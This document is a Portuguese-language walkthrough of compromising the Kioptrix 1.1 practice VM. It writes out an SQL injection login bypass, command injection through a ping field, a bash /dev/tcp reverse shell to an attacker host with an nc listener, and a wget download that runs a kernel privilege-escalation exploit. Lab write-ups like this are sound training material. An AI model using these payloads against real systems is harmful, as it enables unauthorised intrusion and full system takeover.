0. Identificar o endereço IP das máquinas virtuais.
![2a7194ffea09bc3c11c3a2138cd29f61.png](../_resources/2a7194ffea09bc3c11c3a2138cd29f61.png)
* * *
1. Enumeração
1.1 Enumeração de portas TCP
``nmap 192.168.0.103``
![7e6817c3f4c1697f65a9557734fc5f6e.png](../_resources/7e6817c3f4c1697f65a9557734fc5f6e.png)

Foram identificados alguns serviços relevantes em execução na máquina analisada, muitos deles em versões consideradas obsoletas. Após uma pesquisa preliminar por exploits públicos associados a esses serviços, não foram encontradas correspondências diretas. Ainda assim, permanece a possibilidade de existirem outras vulnerabilidades não documentadas ou específicas do ambiente.

Diante disso, optou-se por priorizar a análise do servidor web ativo, considerando sua exposição e potencial superfície de ataque.

Observação: Não foi realizada uma varredura TCP completa devido ao tempo elevado de execução. Recomenda-se executá-la em segundo plano após a varredura inicial, a fim de garantir uma enumeração mais abrangente dos serviços disponíveis.
* * *
2. Servidor web
2.1 Formulário de login
![295dbc393073c5088528ada5bd72eb94.png](../_resources/295dbc393073c5088528ada5bd72eb94.png)

Ao acessar, http://192.168.0.103 aparece um formulário de login, possivelmente vulnerável a injeção de SQL. Testei com a versão padrão admin' or 1=1 # e funcionou!

Por que funcionou? Possivelmente porque a consulta está neste formato:

``SELECT * from users where username="$_REQUEST["username"]" and password="$_REQUEST["password"]"``

Após o envio admin" or 1=1 #, a avaliação é a seguinte:
``SELECT * from users where username="admin" or 1=1 # //ignored`` que nos permite fazer login como administrador.
A inclusão da cerquilha (#) faz com que o servidor de banco de dados considere todo o texto subsequente como um comentário. Isso anula a cláusula AND password="...", forçando a aplicação a validar apenas a primeira parte da sentença, que sempre retornará um resultado positivo (verdadeiro).
  2.2 Interface de administração
![0eb7144927a0383ae39376d08ddf0b9f.png](../_resources/0eb7144927a0383ae39376d08ddf0b9f.png)
O comportamento identificado indica uma possível vulnerabilidade a Execução Remota de Código (RCE). Diante disso, torna-se pertinente avaliar se é possível manipular a entrada fornecida para verificar a ocorrência de execução de comandos no servidor
Entrada: 127.0.0.1
Saída:
**PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=0 ttl=64 time=0.010 ms
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.012 ms
64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.012 ms**
    
**--- 127.0.0.1 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss, time 1998ms
rtt min/avg/max/mdev = 0.010/0.011/0.012/0.003 ms, pipe 2**

Entrada: 127.0.0.1; whoami
Saída:
`**PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=0 ttl=64 time=0.007 ms
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.012 ms
64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.013 ms****
    
****--- 127.0.0.1 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss, time 1999ms
rtt min/avg/max/mdev = 0.007/0.010/0.013/0.004 ms, pipe 2
apache**

``whoami`` O Apache retornou! Conseguimos executar comandos arbitrários. Vamos obter um shell iniciando um listener na máquina atacante.
O Ping funciona porque a aplicação sofre de Injeção de Comando, enviando o que você digita direto para o terminal do Linux sem filtragem.

* * *
3. Obtendo a Shell Reversa
No Kali Linux (Atacante): Preparamos o ouvinte na porta 443.
``nc -nlvp 443``
No Site (Alvo): Injetamos o comando para conectar de volta:
``127.0.0.1; bash -i >& /dev/tcp/192.168.1.3/443 0>&1``
![c6d1597a318e07147875b53add805f1b.png](../_resources/c6d1597a318e07147875b53add805f1b.png)
Sucesso! Conseguimos acesso inicial como o usuário apache.
* * *
4. Escalonamento de Privilégios (Privesc)
![6ba54edee908bf6046ee0676cb0cbdcd.png](../_resources/6ba54edee908bf6046ee0676cb0cbdcd.png)

Identificamos o exploit ip_append_data() Ring0 como um vetor viável para esta versão de Kernel.
Execução do Exploit:
Preparação: Compilamos o exploit localmente no Kali e o disponibilizamos via servidor web:
``gcc -o priv priv.c
mv priv /var/www/html/
service apache2 start``
No Alvo (Vítima): Navegamos até a pasta /tmp (onde temos permissão de escrita), baixamos e executamos o binário:
``cd /tmp
wget http://192.168.1.3/priv
chmod 755 priv
./priv``
* * *
5. Conclusão: Root  Alcançado
Ao final da execução do exploit, rodamos o comando ``whoami``
Saída: root

 ![51ce467286dac3d4255a489288ff7abf.png](../_resources/51ce467286dac3d4255a489288ff7abf.png)

A máquina Kioptrix 1.1 foi dominada! Este laboratório demonstrou a importância de validar entradas de usuários (para evitar SQLi e Command Injection) e de manter o Kernel do sistema operacional atualizado para prevenir privilégios elevados por exploits conhecidos.
